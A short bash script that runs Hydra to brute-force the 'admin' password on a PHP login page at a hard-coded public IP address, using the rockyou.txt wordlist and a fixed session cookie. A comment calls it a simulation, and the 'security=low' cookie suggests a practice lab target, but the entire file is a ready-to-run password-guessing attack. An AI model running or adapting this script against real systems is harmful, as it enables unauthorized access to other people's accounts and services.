#!/bin/bash

# Target IP address
TARGET_IP="34.118.94.148"

# Run Hydra to simulate brute force attacks on the PHP login page
hydra -l admin -P /usr/share/wordlists/rockyou.txt $TARGET_IP http-post-form \
"/index.php:username=^USER^&password=^PASS^&Login=Login:H=Cookie: security=low; PHPSESSID=7rgfq0q4032b7kbdd0b0d1cgel:Login failed! Invalid username or password." -V
